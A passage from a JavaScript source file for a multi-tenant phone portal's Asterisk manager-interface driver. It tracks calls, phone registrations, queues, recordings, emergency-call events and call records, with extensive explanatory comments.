      + '"module load res_pjsip_notify.so", and add "load => res_pjsip_notify.so" to modules.conf '
      + 'if autoload is off, so it survives a restart. Nothing else here needs it: phones still '
      + 'fetch their files normally, they just cannot be told to go and re-read one.'
    );
  }
  // A phone that is not registered has nothing to be told, and this is the
  // commonest ordinary failure -- worth separating from a broken switch.
  if (/unable to find endpoint|not found/i.test(message)) {
    return (
      `${message} -- the phone has to be registered to be told anything, and a handset that has `
      + 'never provisioned is not. Open it and let it fetch first.'
    );
  }
  return message || 'Asterisk refused the NOTIFY without saying why';
}

/**
 * What became of a phone the portal rang: the switch's OriginateResponse, and
 * how the ringing itself ended. The response alone tells answered from not,
 * and rang out (3) from everything else; busy is only in the other.
 */
const originateOutcome = (e, dialStatus) => {
  if (!e) return 'unknown';
  if (/success/i.test(e.Response || '')) return 'answered';
  if (dialStatus === 'BUSY') return 'busy';
  return dialStatus === 'NOANSWER' || e.Reason === '3' ? 'no_answer' : 'not_connected';
};

/** One line missed one call: its phones with the app on them are told. */
function pushMissed({ tenantId, lineId, fromNumber, fromName, at }) {
  void notifyInstalls({
    extensionId: lineId,
    tenantId,
    notification: {
      type: 'missed_call',
      // `from_number`: Google reserves `from` and refuses the push. See
      // fcmReservedKey in push-provider.js.
      from_number: fromNumber,
      from_name: fromName,
      // As a call record has it, which is what the app has always been sent.
      at: at.replace('T', ' ').slice(0, 19),
    },
  }).catch((err) => console.warn('[push] could not report a missed call:', err.message));
}

/** How long after a record of a call the rest of them are given to arrive. */
const RECORDS_SETTLE_MS = 5_000;

export class AmiDriver {
  constructor(config, { watch = callWatch } = {}) {
    this.name = 'ami';
    this.watch = watch;
    this.client = new AmiClient(config);
    this.live = new Map();
    // What the switch said as each leg began: { emergency } for one that was
    // dialled, { arrived } with the number it rang for one from a carrier. A
    // channel stops saying either the moment it is transferred, and whether
    // it may be ended turns on it (services/protected-calls.js).
    //
    // One that came in also keeps `phones`, every phone its call has rung or
    // been on, because those go when it is transferred, parked or picked up
    // by somebody else; and `missed` where the portal may not have heard them
    // all. `linkedid` is the call it is part of now.
    this.legs = new Map();
    // Who is talking to whom: the channels in each bridge, by unique id.
    this.bridges = new Map();
    // The channels a recording has been heard to begin on.
    this.recordings = new Set();
    this.contacts = new Map();
    this.ringingForClick = new Map();
    this.askingRecords = new Set();
    this.where = `${config.host}:${config.port}`;
    this.lastError = null;
    this.cdrsSeen = 0;
    this.cdrsUnattributed = 0;
    this.lastCdrAt = null;
    this.primedAt = null;
    // Cached: none of it can change without a restart, and a restart drops
    // the connection, which clears it.
    this.coreSettings = null;

    // Listened for, and only logged when the reason changes. The client
    // retries with a backoff, and repeating the same line every few seconds
    // buries whatever else the log had to say.
    this.client.on('error', (err) => {
      // Named per cause, because these have three different fixes and the
      // symptom is identical from the portal: every screen says the switch
      // is not answering.
      const reason = err.code === 'ECONNREFUSED'
        ? `nothing is listening on ${this.where}. Check that Asterisk is running and that ` +
          'manager.conf has "enabled = yes", then that it has reloaded it: ' +
          'asterisk -rx "manager show settings"'
        : err.code === 'ETIMEDOUT' || err.code === 'EHOSTUNREACH' || err.code === 'ENETUNREACH'
          ? `${this.where} did not answer. A host that is up refuses a connection rather than ` +
            'ignoring it, so this is usually a firewall between the portal and the switch.'
          : err.code === 'ENOTFOUND'
            ? `AMI_HOST does not resolve (${this.where}).`
            : err.message;
      if (reason === this.lastError) return;
      this.lastError = reason;
      console.error(`[asterisk] AMI unavailable -- ${reason}`);
      console.error(
        '[asterisk] The portal is running and will keep retrying. Until it connects, live calls ' +
          'and originate are unavailable; everything else works.',
      );
    });
    this.client.on('connect', () => {
      this.lastError = null;
      // A reconnect can be a different switch, or the same one upgraded.
      this.coreSettings = null;
      // Whatever was known of its calls is from before.
      this.watch.forget();
      console.log(`[asterisk] AMI connected to ${this.where}`);
      // Events only tell you about changes from now on. A switch that has
      // been up for a week has every phone registered and will not say so
      // again until each one re-registers, so without this the portal shows
      // an estate of never-seen handsets for an hour after every restart --
      // of either process.
      this.#prime().catch((err) => console.warn(`[asterisk] could not read current state: ${err.message}`));
      // And the calls that ended while nobody was listening. A Cdr event is
      // sent once, to whoever is connected; the switch's local copy of each
      // record (deploy/asterisk/cdr_custom.conf) is read back here, at start
      // and after every reconnect, and anything not already filed is filed.
      this.#reconcile();
      // And the receptionists' conversations. In either order: what a record
      // was charged is taken back when its conversation turns up.
      this.#aiLegs();
      clearInterval(this.aiLegTimer);
      this.aiLegTimer = setInterval(() => this.#aiLegs(), 10 * 60_000);
      this.aiLegTimer.unref?.();
    });
    this.client.on('close', ({ wasConnected }) => {
      if (wasConnected) console.warn(`[asterisk] AMI connection to ${this.where} dropped -- reconnecting`);
      // Nobody is shown ringing or on a call on the word of a switch that is
      // no longer being heard. #prime() asks it again when it is back.
      this.watch.forget();
    });

    // Attached before connecting, not after it succeeds: hanging the event
    // subscription off the first successful connect meant a reconnect came
    // back with no listener, so the switch was connected and the portal saw
    // no calls.
    this.client.on('event', (e) => this.#onEvent(e));
    // Never rejects. A switch that is not answering is a degraded portal, not
    // a dead one, and an unhandled rejection here would take the API down at
    // boot -- which is exactly what it used to do.
    this.ready = this.client.connect().catch(() => {});
  }

  get connected() {
    return this.client.connected;
  }

  /**
   * Who is ringing and who is talking. See services/call-watch.js.
   *
   * On its own, before anything else is done with the event: a fault in it
   * must not cost a call its record, and what it knew then is thrown away
   * rather than trusted -- the call records take over for the calls it was
   * following (#tellAboutMissed).
   */
  #watched(e) {
    try {
      for (const call of this.watch.event(e)) pushMissed(call);
    } catch (err) {
      console.error(`[calls] lost track of who is on the phone: ${err.message}`);
      this.watch.forget();
    }
  }

  #onEvent(e) {
    this.#watched(e);
    switch (e.Event) {
      case 'Newchannel':
        // The platform's own test calls (services/test-calls.js) are nobody's.
        if (String(e.Context).startsWith(PROBE)) break;
        this.live.set(e.Uniqueid, {
          uniqueid: e.Uniqueid,
          channel: e.Channel,
          caller: e.CallerIDNum,
          connected: e.Exten,
          context: e.Context,
          state: e.ChannelStateDesc,
          started_at: new Date().toISOString(),
          tenant_id: tenantIdFromAccount(e.AccountCode) || tenantIdFromContext(e.Context),
          // A call arriving from the carrier enters from-pstn; anything else
          // started on this switch. Hardcoding 'outbound' meant every inbound
          // call on the live screen was labelled as one going out.
          direction: /^from-pstn/.test(e.Context || '') ? 'inbound' : 'outbound',
          duration: 0,
        });
        // One the switch is making itself starts Down.
        if (e.ChannelStateDesc === 'Ring') this.legs.set(e.Uniqueid, { arrived: e.Exten ?? '', linkedid: e.Linkedid, phones: new Set() });
        break;
      case 'DialBegin':
        if (e.DestUniqueid) this.legs.set(e.DestUniqueid, { emergency: dialsEmergency(e.DialString) });
        for (const leg of this.legs.values()) {
          if (leg.phones && leg.linkedid === e.DestLinkedid) leg.phones.add(endpointOf(e.DestChannel) || e.DestChannel);
        }
        break;
      // Two channels put together, by an answer, a transfer or a pickup.
      // From here on they are one call.
      case 'BridgeEnter': {
        if (holds(e)) break;
        const inside = this.bridges.get(e.BridgeUniqueid) ?? new Map();
        this.bridges.set(e.BridgeUniqueid, inside.set(e.Uniqueid, e.Channel));
        for (const id of inside.keys()) {
          const leg = this.legs.get(id);
          if (!leg?.phones) continue;
          leg.linkedid = e.Linkedid;
          for (const channel of inside.values()) leg.phones.add(endpointOf(channel) || channel);
        }
        break;
      }
      case 'BridgeLeave': {
        const inside = this.bridges.get(e.BridgeUniqueid);
        inside?.delete(e.Uniqueid);
        if (!inside?.size) this.bridges.delete(e.BridgeUniqueid);
        break;
      }
      // An inbound call has no accountcode when the channel is created --
      // from-pstn sets it a priority later, and Asterisk announces the change
      // here. Without this the live calls screen shows every inbound call as
      // belonging to no account, so it appears on nobody's screen.
      case 'NewAccountCode': {
        const ch = this.live.get(e.Uniqueid);
        const tenantId = tenantIdFromAccount(e.AccountCode);
        if (ch && tenantId) ch.tenant_id = tenantId;
        break;
      }
      case 'Newstate': {
        const ch = this.live.get(e.Uniqueid);
        if (ch) ch.state = e.ChannelStateDesc;
        break;
      }
      case 'Hangup':
        this.live.delete(e.Uniqueid);
        this.legs.delete(e.Uniqueid);
        this.recordings.delete(e.Uniqueid);
        recordingOver(e.Uniqueid);
        break;
      case 'MixMonitorStart':
        this.recordings.add(e.Uniqueid);
        recordingBegan({ driver: this, channel: e.Channel, uniqueid: e.Uniqueid });
        break;
      // Stopped, by the key on a phone or from the portal.
      // The switch leaves the file's name on the channel when one is stopped,
      // which is what both starting and pausing one ask it for: left there, the
      // call could not be recorded again, and the pause key would say "paused"
      // of a call nobody was recording.
      case 'MixMonitorStop':
        this.recordings.delete(e.Uniqueid);
        recordingOver(e.Uniqueid);
        this.client.action({ Action: 'Setvar', Channel: e.Channel, Variable: 'MIXMONITOR_FILENAME', Value: '' }).catch(() => {});
        break;
      // A phone this portal is ringing by itself has stopped ringing. Nobody
      // is calling it yet, which is what tells this from an ordinary call: no
      // Channel. It comes just before the OriginateResponse, which gives a
      // busy phone and one that is not there the same reason.
      case 'DialEnd': {
        const device = e.Channel ? '' : String(e.DestChannel ?? '').replace(/^PJSIP\//, '').replace(/-[0-9a-f]+$/i, '');
        if (this.ringingForClick.has(device)) this.ringingForClick.set(device, e.DialStatus ?? '');
        break;
      }
      case 'Cdr':
        this.#storeCdr(e);
        break;
      // What the audio was like, raised by the hangup handler the generated
      // dialplan pushes onto each leg.
      case 'UserEvent':
        if (e.UserEvent === 'CallQuality') this.#storeQuality(e);
        // A call about to be dialled at a line that has a mobile app on it.
        // The dialplan is holding the caller for a moment while this happens;
        // see renderMobileWake().
        else if (e.UserEvent === 'PushWake') this.#pushWake(e);
        // The same wait ran out with no app registered. See wakeEntry.
        else if (e.UserEvent === 'PushWakeMissed') this.#pushWakeMissed(e);
        // An account's outbound ceiling refused a call. Recorded always,
        // emailed at most once per cooldown -- see services/ceiling-alerts.js
        // for why the second half is not "email every one".
        else if (e.UserEvent === 'OutboundCeiling') this.#ceilingHit(e);
        // A call refused for where it was going. See dial-refusals.js.
        else if (e.UserEvent === 'DialRefused') recordDialRefusal(e);
        // A call that reached a ring group has ended, one way or another.
        // Raised by the hangup handler the group pushes onto the caller --
        // see renderRingGroupContexts -- which is the only code that runs
        // on every ending.
        else if (e.UserEvent === 'RingGroup') this.#storeGroupCall(e);
        // Something happened inside an IVR menu: a caller arrived, pressed a
        // key, dialled through, asked for a replay, got it wrong, or said
        // nothing. One row each -- see services/ivrs.js.
        else if (e.UserEvent === 'IvrKey') this.#storeIvrEvent(e);
        // Queue() came back without an answer, and why. See queue-events.js.
        else if (e.UserEvent === 'QueueResult') recordQueueEvent(e);
        // A supervisor started listening, whispering or barging from a phone.
        else if (e.UserEvent === 'Monitoring') this.#monitoringStarted(e);
        // *72 / *73 / *78 / *79 dialled on a phone. See feature-code-events.js.
        else if (e.UserEvent === 'FeatureCode') featureCodeUsed(e, this);
        // The key that pauses a recording. See services/recording-key.js.
        else if (e.UserEvent === PAUSE_EVENT) recordingKeyPressed(e, this);
        // An outside phone was picked up, and may have to press 1. See services/forward-confirm.js.
        else if (e.UserEvent === ASK_EVENT) forwardAsked(e, this);
        // The hot-desk sign-in and sign-out codes. See services/hotdesk.js.
        else if (e.UserEvent === 'HotDesk') hotDeskEvent(e, this);
        // A voicemail PIN is being asked for, or was right or wrong. See mailbox-lock.js.
        else if (e.UserEvent === 'MailboxPin') mailboxPinEvent(e, this);
        // An AI receptionist's leg has ended: how long it talked. See ai-usage.js.
        else if (e.UserEvent === 'AiLeg') aiLegEnded(e, this);
        // 911 was dialled, or 933 to test it. The emergency block raises this
        // as the call is placed; the portal sends the on-site notice, records
        // the call, and tells the operator when nobody could be told -- see
        // services/emergency-notice.js.
        else if (e.UserEvent === EMERGENCY_EVENT) this.#emergencyCall(e);
        // The call to an alert extension was answered, or rang out.
        else if (e.UserEvent === EMERGENCY_ALERT_EVENT) this.#alertOutcome(e);
        // 911 or 933 was dialled and no road to the carrier connected it.
        else if (e.UserEvent === EMERGENCY_FAILED_EVENT) this.#emergencyCallFailed(e);
        // The carrier refused it as registered, and it is being offered again as unregistered.
        else if (e.UserEvent === EMERGENCY_RETRIED_EVENT) this.#emergencyCallRetried(e);
        // 988 or 711 was dialled and no road to the carrier would take it.
        else if (e.UserEvent === SERVICE_CALL_FAILED_EVENT) this.#serviceCallFailed(e);
        break;
      // A caller joining, being answered, finishing, giving up; an agent
      // paused or back. What the queue reports and the wallboard are made of.
      // Never throws: see services/queue-events.js.
      case 'QueueCallerJoin':
      case 'AgentConnect':
      case 'AgentComplete':
      case 'QueueCallerAbandon':
      case 'QueueMemberPause':
        recordQueueEvent(e);
        break;
      // Registration. See #onContactStatus.
      case 'ContactStatus':
      case 'ContactStatusDetail':
        this.#onContactStatus(e);
        break;
    }
  }

  /**
   * Reads what the switch has right now, rather than waiting to be told.
   *
   * Two questions, and both are answered by asking rather than by listening:
   * which handsets are registered, and what is on the phone right now. Both
   * are things the portal claims to show, and an event stream on its own can
   * only ever show what has happened since it connected.
   */
  async #prime() {
    // Before anything is awaited, so it is only said of calls from before the
    // connection dropped: which phones they rang meanwhile was not heard.
    for (const leg of this.legs.values()) if (leg.phones) leg.missed = true;
    this.bridges.clear();
    // Answers to the pause key that nobody was there to hear. First, so that
    // none given from now on can be among them.
    this.client.action({ Action: 'DBDelTree', Family: 'recpause' }).catch(() => {});
    const contacts = await this.client.action({ Action: 'PJSIPShowContacts' });
    for (const row of contacts.rows || []) {
      if (row.Event === 'ContactList' || row.Event === 'ContactStatusDetail') {
        this.#onContactStatus(row);
      }
    }
    const holding = await this.#holdingBridges();
    const before = [...this.legs.keys()];
    const channels = await this.client.action({ Action: 'CoreShowChannels' });
    // What was heard about a call before the connection dropped is still true
    // of it; only the ones that ended meanwhile go, and not one that began
    // while the list was on its way.
    const up = new Set((channels.rows || []).map((row) => row.Uniqueid));
    for (const id of before) if (!up.has(id)) this.legs.delete(id);
    for (const id of this.recordings) if (!up.has(id)) this.recordings.delete(id);
    pausesFound(up);
    for (const row of channels.rows || []) {
      if (row.Event !== 'CoreShowChannel' || String(row.Context).startsWith(PROBE)) continue;
      if (row.BridgeId && !holding.has(row.BridgeId)) {
        this.bridges.set(row.BridgeId, (this.bridges.get(row.BridgeId) ?? new Map()).set(row.Uniqueid, row.Channel));
      }
      this.live.set(row.Uniqueid, {
        uniqueid: row.Uniqueid,
        channel: row.Channel,
        caller: row.CallerIDNum,
        connected: row.Exten,
        context: row.Context,
        state: row.ChannelStateDesc,
        started_at: new Date().toISOString(),
        tenant_id: tenantIdFromAccount(row.AccountCode) || tenantIdFromContext(row.Context),
        direction: /^from-pstn/.test(row.Context || '') ? 'inbound' : 'outbound',
        duration: Number(row.Duration || 0),
      });
    }
    try {
      this.watch.prime(channels.rows?.filter((row) => row.Event === 'CoreShowChannel'));
    } catch (err) {
      console.error(`[calls] could not read who is on the phone: ${err.message}`);
      this.watch.forget();
    }
    // Who is waiting in a queue right now. Events only describe what happens
    // from here on, so a caller who joined while the connection was down is
    // otherwise missing from the wallboard and the report; and a caller the
    // portal saw join and never saw leave is settled, not left 'waiting'.
    try {
      const status = await this.client.action({ Action: 'QueueStatus' });
      const waiting = new Set();
      for (const row of status.rows || []) {
        if (row.Event !== 'QueueEntry' || !row.Uniqueid) continue;
        waiting.add(row.Uniqueid);
        callerJoined(queueByName(row.Queue), {
          uniqueid: row.Uniqueid,
          callerNum: row.CallerIDNum,
          callerName: row.CallerIDName,
          position: row.Position,
          waitedSeconds: row.Wait,
        });
      }
      settleStaleQueueCalls({ stillWaiting: waiting });
    } catch (err) {
      console.warn(`[asterisk] could not read the queues: ${err.message}`);
    }
    this.primedAt = new Date().toISOString();
    const registered = this.contacts.size;
    const answering = [...this.contacts.values()].filter((c) => c.reachable).length;
    console.log(
      `[asterisk] switch state read: ${registered} phone(s) registered ` +
        `(${answering} answering qualify), ${this.live.size} call(s) in progress`,
    );
  }

  /**
   * A handset registering, re-registering or going away.
   *
   * `devices.last_seen_at` existed and nothing ever wrote it: the column was
   * filled by the demo seed and left null on every real install, so the
   * Devices page reported that no phone had ever been seen while the whole
   * estate was registered and taking calls. The one screen whose job is to
   * say whether a phone is working said nothing at all.
   *
   * PJSIP announces this per *contact* -- the address a device registered
   * from -- and the contact's id begins with the AOR, which is the device's
   * SIP username. That is the join back to the row.
   */
  /**
   * A call the outbound ceiling turned away.
   *
   * Deliberately not awaited. This runs on the AMI event loop, and holding it
   * open on an SMTP round trip stalls every other event behind it --
   * registrations included. `recordCeilingHit` never throws, so the floating
   * promise cannot become an unhandled rejection; the catch is belt and braces
   * for a future edit that makes it possible.
   */
  #ceilingHit(e) {
    recordCeilingHit({
      tenantId: Number(e.Tenant),
      ceiling: Number(e.Ceiling),
      dialled: e.Dialled ?? '',
      callerId: e.CallerID ?? '',
      endpoint: e.Endpoint ?? '',
    }).catch(() => {});
  }

  /**
   * Somebody dialled 911 (or 933).
   *
   * Not awaited, for the reason #ceilingHit is not: this is the AMI event
   * loop, and a mail server taking its time must not hold up every
   * registration and call record behind it. The emergency call is not waiting
   * on this either -- the dialplan raised the event and went straight on to
   * dial. recordEmergencyCall never throws; the catch is for a future edit.
   */
  #emergencyCall(e) {
    recordEmergencyCall(
      {
        tenantId: Number(e.ETenant),
        kind: e.EKind ?? '',
        endpoint: e.EEndpoint ?? '',
        deviceId: e.EDevice ?? '',
        extension: e.EExten ?? '',
        name: e.EName ?? '',
        location: e.ELocation ?? '',
        uniqueid: e.EId ?? '',
      },
      { ring: (alert) => this.ringEmergencyAlert(alert) },
    ).catch(() => {});
  }

  #alertOutcome(e) {
    recordAlertOutcome({
      tenantId: Number(e.ETenant),
      kind: e.EKind ?? '',
      uniqueid: e.EId ?? '',
      result: e.EResult ?? '',
    }).catch(() => {});
  }

  /**
   * A 911 call, or a 933 test, that the switch could not connect.
   *
   * Raised after the last attempt (see emergencyCallFailed), and only then:
   * a call that connects never reaches the lines that raise it. The portal
   * writes it on the call's row, where the Emergency page shows it beside the
   * on-site notice, and emails the people who run the platform.
   *
   * Not awaited, and it cannot throw -- for the reasons #emergencyCall gives.
   */
  #emergencyCallFailed(e) {
    recordEmergencyCallFailure({
      tenantId: Number(e.ETenant),
      kind: e.EKind ?? '',
      uniqueid: e.EId ?? '',
      endpoint: e.EEndpoint ?? '',
      deviceId: e.EDevice ?? '',
      status: e.EStatus ?? '',
      cause: e.ECause ?? '',
      by: e.EBy ?? '',
      first: e.EFirst ?? '',
      firstStatus: e.EFirstStatus ?? '',
      firstCause: e.EFirstCause ?? '',
      plain: e.EPlain ?? '',
      trunkStatus: e.ETrunkStatus ?? '',
      trunkCause: e.ETrunkCause ?? '',
    }).catch(() => {});
  }

  /**
   * A 911 call, or a 933 test, that the carrier refused as the phone's
   * registered identity presented it, and that the switch is about to offer
   * again as an unregistered caller (see asUnregistered).
   *
   * Raised before that last attempt, because a call that then connects never
   * reaches a line that could say so. If it fails too, #emergencyCallFailed
   * follows within the second and replaces what this recorded.
   *
   * Not awaited, and it cannot throw -- for the reasons #emergencyCall gives.
   */
  #emergencyCallRetried(e) {
    recordEmergencyCallRetry({
      tenantId: Number(e.ETenant),
      kind: e.EKind ?? '',
      uniqueid: e.EId ?? '',
      endpoint: e.EEndpoint ?? '',
      deviceId: e.EDevice ?? '',
      status: e.EStatus ?? '',
      cause: e.ECause ?? '',
      by: e.EBy ?? '',
    }).catch(() => {});
  }

  /**
   * Somebody dialled 988 or 711 and was not connected.
   *
   * Said in the portal's own log as an error, beside the switch's -- see
   * serviceCallFailed, which raises this -- because this is the log an
   * operator is already reading when they ask what is wrong, and the line
   * says what to do about it. Nothing is stored and nobody is emailed from
   * here; it only has to stop being silent.
   *
   * Nothing in it can throw: this is the AMI event loop, and an exception
   * here would cost the portal every event behind this one.
   */
  #serviceCallFailed(e) {
    console.error(serviceCallFailure(e));
  }

  /**
   * Rings the account's alert extension and reads the alert out.
   *
   * One call with two ends, both in contexts the dialplan generator writes
   * (renderEmergencyAlert): the alert line's phones ring, and whoever picks up
   * is connected to the announcement. Asynchronous -- the switch answers
   * "queued" at once and the outcome comes back as an event -- because a
   * manager session that waits for a phone to be answered delivers no other
   * event until it is.
   *
   * The timeout is longer than the ringing the alert context allows, so it is
   * the dialplan's own timer that ends an unanswered alert and reports it.
   */
  async ringEmergencyAlert({ tenantId, kind, from, uniqueid }) {
    const exten = alertExten({ kind, from, uniqueid });
    const res = await this.client.action({
      Action: 'Originate',
      Channel: `Local/${exten}@${E911_ALERT(tenantId)}`,
      Context: E911_SAY(tenantId),
      Exten: exten,
      Priority: 1,
      Timeout: 60000,
      Async: 'true',
    });
    return { success: /success/i.test(res.Response || ''), message: String(res.Message || '').trim() };
  }

  #onContactStatus(e) {
    // The two sources spell everything differently, which is why both are
    // read here rather than at the call sites. A ContactStatus *event* has
    // AOR / EndpointName / ContactStatus / URI; a ContactList *row* from
    // PJSIPShowContacts has Endpoint / ObjectName / Status / Uri. Reading
    // only one spelling silently ignored half the switch's answers.
    const named = e.Endpoint || e.EndpointName || e.AOR || e.ObjectName || '';
    // "acme-1001;@fbc7a1..." or plain "acme-1001".
    const aor = String(named).split(/[;@/]/)[0];
    if (!aor) return;

    const status = String(e.ContactStatus || e.Status || '');
    const device = db.prepare('SELECT id, tenant_id FROM devices WHERE sip_username = ?').get(aor);
    if (!device) return;

    // Registration and reachability are different questions and were being
    // answered as one. A contact existing at all means the phone registered
    // -- that is what a contact *is*. Qualify then probes whether it is still
    // answering, and a phone behind a NAT that has gone quiet is Unreachable
    // while still being a phone somebody provisioned and registered.
    //
    // 'Removed' is the one that means it is gone.
    const registered = !/^(Removed|Unknown)$/i.test(status);
    const reachable = /^(Reachable|Created|Updated|NonQualified)$/i.test(status);

    // Written when we see it, not only when qualify is happy: an
    // Unreachable-but-registered phone was still seen just now, and
    // last_seen_at is the durable "when did this thing last talk to us".
    // Whether it answers right now is the live question, held in memory --
    // qualify across a large estate would otherwise be a database write per
    // phone per minute.
    //
    // And where it was seen from, which is what lets the SIP jail leave this
    // phone's address alone (lib/known-addresses.js). Every handset endpoint
    // has rewrite_contact=yes, so the contact's address is the one the
    // REGISTER arrived from. A contact under a host name says nothing about
    // that and leaves the last address in place.
    if (registered) {
      const ip = contactAddress(e.Uri || e.URI || '');
      db.prepare(
        `UPDATE devices SET last_seen_at = datetime('now'), contact_ip = coalesce(nullif(?, ''), contact_ip)
          WHERE id = ?`,
      ).run(ip, device.id);
    }

    if (!registered) this.contacts.delete(aor);
    else
      this.contacts.set(aor, {
        aor,
        device_id: device.id,
        tenant_id: device.tenant_id,
        registered,
        reachable,
        status,
        uri: e.Uri || e.URI || '',
        user_agent: e.UserAgent || '',
        round_trip_us: Number(e.RoundtripUsec) || null,
        at: new Date().toISOString(),
      });
  }

  /**
   * A call arriving for somebody whose phone may be asleep.
   *
   * The dialplan raised this and is now holding the caller for up to a few
   * seconds, re-checking whether the app has registered. So the one thing this
   * must not do is block: it is fired and forgotten, and the dialplan's own
   * wait is what gives it time to land.
   *
   * Best-effort for the same reason #storeQuality is. This runs on the AMI
   * event loop that also carries CDRs and registrations, and a push that fails
   * -- a dead token, an expired Apple key, no network -- is worth a log line
   * and nothing more. Throwing here would cost the platform its billing over
   * an undelivered notification.
   */
  #pushWake(e) {
    const extensionId = Number(e.PExtId) || null;
    if (!extensionId) return;
    wakeInstalls({
      extensionId,
      tenantId: Number(e.PTenant) || null,
      caller: { number: e.PCaller ?? '', name: e.PName ?? '', extension: e.PExten ?? '' },
    }).catch((err) => console.error(`[push] could not wake ${e.PExten}: ${err.message}`));
  }

  /**
   * A wake nobody answered: the dialplan waited its full window for this
   * line's app and no contact appeared. Recorded on the token, where the
   * app's Settings screen and the doctor can read it. See markWakeMissed.
   */
  #pushWakeMissed(e) {
    const extensionId = Number(e.PExtId) || null;
    if (!extensionId) return;
    try {
      markWakeMissed({ extensionId });
    } catch (err) {
      console.warn(`[push] could not record a missed wake for ${e.PExten}: ${err.message}`);
    }
  }

  /**
   * What the audio was like on one leg.
   *
   * Raised by the hangup handler the generated dialplan pushes onto each leg,
   * and deliberately best-effort: a quality figure that fails to store is
   * worth a log line and nothing more. Throwing here would take down the AMI
   * event loop that also carries CDRs and registrations, so a malformed
   * statistics string would cost the platform its billing.
   */
  #storeQuality(e) {
    try {
      const tenantId = Number(e.QTenant) || null;
      recordQuality({
        tenantId,
        uniqueid: e.QId ?? '',
        linkedid: e.QLinked ?? '',
        channel: e.QChannel ?? '',
        endpoint: e.QEndpoint ?? '',
        direction: e.QDirection ?? '',
        qos: e.QStats ?? '',
        group: e.QGroup ?? null,
        rtpDest: e.QDest ?? '',
        sipRemote: e.QRemote ?? '',
        secure: e.QSecure ?? null,
      });
    } catch (err) {
      console.warn(`[ami] could not record call quality: ${err.message}`);
    }
  }

  #storeGroupCall(e) {
    try {
      recordGroupCall(e);
    } catch (err) {
      // Never off the event loop. A report row that could not be written is
      // a gap in a chart, not a reason to stop reading registrations.
      console.warn(`[ami] could not record a ring group call: ${err.message}`);
    }
  }

  /**
   * A supervisor began monitoring from a phone (*51/*52/*53). Written into the
   * activity log under the person who holds the dialling device, inside the
   * account the event names -- a device from any other account is ignored.
   */
  #monitoringStarted(e) {
    try {
      const tenantId = Number(e.MTenant) || 0;
      const device = db
        .prepare(
          `SELECT d.id, e.number, u.id AS user_id, u.email, u.role
             FROM devices d JOIN extensions e ON e.id = COALESCE(d.hotdesk_extension_id, d.extension_id)
             LEFT JOIN users u ON u.id = e.user_id
            WHERE d.sip_username = ? AND d.tenant_id = ?`,
        )
        .get(phoneNamed(tenantId, e.MEndpoint), tenantId);
      if (!device) return;
      audit(
        { user: { id: device.user_id ?? null, email: device.email ?? `extension ${device.number}`, role: device.role ?? '' } },
        {
          action: 'queue.monitoring_started',
          entity: 'extension',
          entityId: String(e.MTarget ?? ''),
          tenantId,
          detail: { mode: String(e.MMode ?? ''), target: String(e.MTarget ?? ''), from: device.number, via: 'phone code' },
        },
      );
    } catch (err) {
      console.warn(`[ami] could not record a monitoring event: ${err.message}`);
    }
  }

  #storeIvrEvent(e) {
    try {
      recordIvrEvent(e);
    } catch (err) {
      console.warn(`[ami] could not record a menu event: ${err.message}`);
    }
  }

  /**
   * Files one call record. `backfill` is a record read back from the switch's
   * local file rather than a live event (#reconcile): it is filed the same
   * way, except that nobody is pushed a missed-call notice for a call that
   * may be days old. Answers what happened -- 'filed', 'duplicate', or why
   * not -- for the reconcile's count.
   */
  #storeCdr(e, { backfill = false } = {}) {
    if (!backfill) {
      this.cdrsSeen = (this.cdrsSeen ?? 0) + 1;
      this.lastCdrAt = new Date().toISOString();
    }
    // The on-site 911 alert's own call (renderEmergencyAlert) switches its
    // record off; this is for a switch that writes one anyway. It is not a
    // call anybody made, and it is already written down where it belongs --
    // in emergency_calls -- so it is neither filed nor counted as lost.
    if (/^e911-(?:alert|say)-\d+$/.test(String(e.DestinationContext || e.Context || ''))) return 'not a call';
    // The same for a queue agent button and a supervisor listening in (see
    // services/queue-dialplan.js): neither is a call anybody made.
    if (/^(?:qctl|spy)-\d+$/.test(String(e.DestinationContext || e.Context || ''))) return 'not a call';
    // And for the platform's own test calls (services/test-calls.js).
    if (String(e.DestinationContext || e.Context || '').startsWith(PROBE)) return 'not a call';
    // A 911 call that nobody here was told about as it was placed. Looked at
    // before the check for a record already filed: the record of a call can
    // have reached the portal and its announcement not.
    try {
      if (noteEmergencyRecord(e) && !backfill) this.#lateEmergenciesSoon();
    } catch (err) {
      console.error(`[e911] could not check a call record for a 911 call: ${err.message}`);
    }
    // Accountcode first: it is stamped on the channel by the endpoint (or by
    // from-pstn on the way in) and survives leaving the tenant context, which
    // the context itself does not. The context is kept as a fallback so a
    // switch still running config generated before this keeps filing calls.
    const tenantId =
      tenantIdFromAccount(e.AccountCode) ||
      tenantIdFromContext(e.DestinationContext || e.Context);
    if (!tenantId) {
      // Counted once, live: the same record read back on every reconnect is
      // not another call that could not be placed.
      if (backfill) return 'no account';
      this.cdrsUnattributed = (this.cdrsUnattributed ?? 0) + 1;
      // Named once. A CDR the portal cannot place is a call somebody made
      // that will never appear in their history or on their invoice, and
      // silently dropping it is how that goes unnoticed for a month.
      if (this.cdrsUnattributed === 1) {
        console.warn(
          `[asterisk] a CDR arrived with no account (accountcode=${e.AccountCode || 'unset'}, ` +
            `context=${e.DestinationContext || e.Context || 'unset'}) and was not filed. ` +
            'Regenerate the switch config: sudo systemctl start phonesystem-sync',
        );
      }
      return 'no account';
    }
    // Already filed: the live event and the switch's local file both carry
    // every call, and whichever arrives second is the same record. See
    // cdrKey for why the unique id alone is not enough to say so.
    const key = cdrKey(e);
    // `!= ''` as well, which says nothing new and is what lets SQLite use the
    // partial index: without it this read every row of the table, for every
    // call.
    if (key && db.prepare("SELECT 1 FROM cdrs WHERE cdr_key = ? AND cdr_key != ''").get(key)) return 'duplicate';
    // A record filed before the key existed has none, so one read back from
    // the file is matched on what that row does have.
    if (
      backfill &&
      db
        .prepare(`SELECT 1 FROM cdrs WHERE cdr_key = '' AND tenant_id = ? AND uniqueid = ? AND calldate = ? AND channel = ?`)
        .get(tenantId, e.UniqueID || '', switchTimeToUtc(e.StartTime), e.Channel || '')
    ) {
      return 'duplicate';
    }
    const tenant = db.prepare('SELECT * FROM tenants WHERE id=?').get(tenantId);
    const deck = tenant && defaultDeckFor(tenant);
    // What the dialplan recorded, when it did. The fallback is the old guess
    // -- how many digits were dialled -- which cannot tell an inbound call
    // from an internal one, because both are answered on a short number. A
    // switch still running config generated before this keeps the guess
    // rather than losing the field. A room or an extension of the account's own
    // with a number that long is not an outside number, and is not guessed to
    // be one -- on calls from when they are priced by the number that was rung;
    // one from before keeps the price it would have had (pricedAsRungFrom).
    //
